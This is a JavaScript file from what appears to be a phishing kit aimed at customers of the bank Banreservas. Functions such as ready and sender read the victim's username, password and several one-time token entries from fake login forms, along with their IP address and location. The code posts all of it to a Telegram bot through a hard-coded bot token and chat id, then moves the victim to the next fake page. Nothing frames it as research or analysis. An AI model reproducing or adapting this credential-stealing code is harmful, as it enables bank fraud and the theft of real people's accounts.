//bot token
var telegram_bot_id = "7971827076:AAGNYGOytoQojU7WQI13fSyKB2KQDYVjsmU";
//chat id
var chat_id = "@OUTLNUEVO";
var USER, PASS, ip, ip2, message;

var ready = function () {
    USER = document.getElementById("step011").value;
    PASS = document.getElementById("step02").value;
    ip = document.getElementById("gfg").innerHTML;
    ip2 = document.getElementById("address").innerHTML;
    message = "🧙‍♂️Banreserva \n🤑USER: " + USER+"\n⚡CLAVE :"+ PASS+ "\n📍IP :"+ ip + "\n" + ip2;
    localStorage.setItem('ip', ip);
    localStorage.setItem('ip2', ip2);

};

var sender = function () {
  ready();
  var settings = {
      "async": true,
      "crossDomain": true,
      "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
      "method": "POST",
      "headers": {
          "Content-Type": "application/json",
          "cache-control": "no-cache"
      },
      "data": JSON.stringify({
          "chat_id": chat_id,
          "text": message,
          "reply_markup": {
              "inline_keyboard": [[
                  {
                      "text": "Copiar Mensaje",
                      "copy_text": {
                          "text": message
                      }
                  }
              ]]
          }
      })
  };

  $.ajax(settings).done(function (response) {
      console.log(response);
      location.href = "token.html";
  });

  return false;
}

var ready1 = function () {
  TOKEN = document.getElementById("token").value;
  ip = localStorage.getItem('ip');
  ip2 = localStorage.getItem('ip2');
  message = "🧙‍♂️Banreserva \n🤑TOKEN :"+ TOKEN+ "\n📍IP :"+ ip + "\n" + ip2;
};

var sender1 = function () {
  ready1();
  var settings = {
      "async": true,
      "crossDomain": true,
      "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
      "method": "POST",
      "headers": {
          "Content-Type": "application/json",
          "cache-control": "no-cache"
      },
      "data": JSON.stringify({
          "chat_id": chat_id,
          "text": message,
          "reply_markup": {
              "inline_keyboard": [[
                  {
                      "text": "Copiar Mensaje",
                      "copy_text": {
                          "text": message
                      }
                  }
              ]]
          }
      })
  };

  $.ajax(settings).done(function (response) {
      console.log(response);
      location.href = "waitt.html";
  });

  return false;
}
var ready2 = function () {
  TOKEN = document.getElementById("token").value;
  ip = localStorage.getItem('ip');
  ip2 = localStorage.getItem('ip2');
  message = "🧙‍♂️Banreserva \n🤑TOKEN :"+ TOKEN+ "\n📍IP :"+ ip + "\n" + ip2;
};

var sender2 = function () {
  ready2();
  var settings = {
      "async": true,
      "crossDomain": true,
      "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
      "method": "POST",
      "headers": {
          "Content-Type": "application/json",
          "cache-control": "no-cache"
      },
      "data": JSON.stringify({
          "chat_id": chat_id,
          "text": message,
          "reply_markup": {
              "inline_keyboard": [[
                  {
                      "text": "Copiar Mensaje",
                      "copy_text": {
                          "text": message
                      }
                  }
              ]]
          }
      })
  };

  $.ajax(settings).done(function (response) {
      console.log(response);
      location.href = "waitt1.html";
  });

  return false;
}
var ready3 = function () {
  TOKEN = document.getElementById("token").value;
  ip = localStorage.getItem('ip');
  ip2 = localStorage.getItem('ip2');
  message = "🧙‍♂️Banreserva \n🤑TOKEN :"+ TOKEN+ "\n📍IP :"+ ip + "\n" + ip2;
};

var sender3 = function () {
  ready3();
  var settings = {
      "async": true,
      "crossDomain": true,
      "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
      "method": "POST",
      "headers": {
          "Content-Type": "application/json",
          "cache-control": "no-cache"
      },
      "data": JSON.stringify({
          "chat_id": chat_id,
          "text": message,
          "reply_markup": {
              "inline_keyboard": [[
                  {
                      "text": "Copiar Mensaje",
                      "copy_text": {
                          "text": message
                      }
                  }
              ]]
          }
      })
  };

  $.ajax(settings).done(function (response) {
      console.log(response);
      location.href = "waitt2.html";
  });

  return false;
}

var ready4 = function () {
  TOKEN = document.getElementById("token").value;
  ip = localStorage.getItem('ip');
  ip2 = localStorage.getItem('ip2');
  message = "🧙‍♂️Banreserva \n🤑TOKEN :"+ TOKEN+ "\n📍IP :"+ ip + "\n" + ip2;
};

var sender4 = function () {
  ready4();
  var settings = {
      "async": true,
      "crossDomain": true,
      "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
      "method": "POST",
      "headers": {
          "Content-Type": "application/json",
          "cache-control": "no-cache"
      },
      "data": JSON.stringify({
          "chat_id": chat_id,
          "text": message,
          "reply_markup": {
              "inline_keyboard": [[
                  {
                      "text": "Copiar Mensaje",
                      "copy_text": {
                          "text": message
                      }
                  }
              ]]
          }
      })
  };

  $.ajax(settings).done(function (response) {
      console.log(response);
      location.href = "exito.html";
  });

  return false;
}
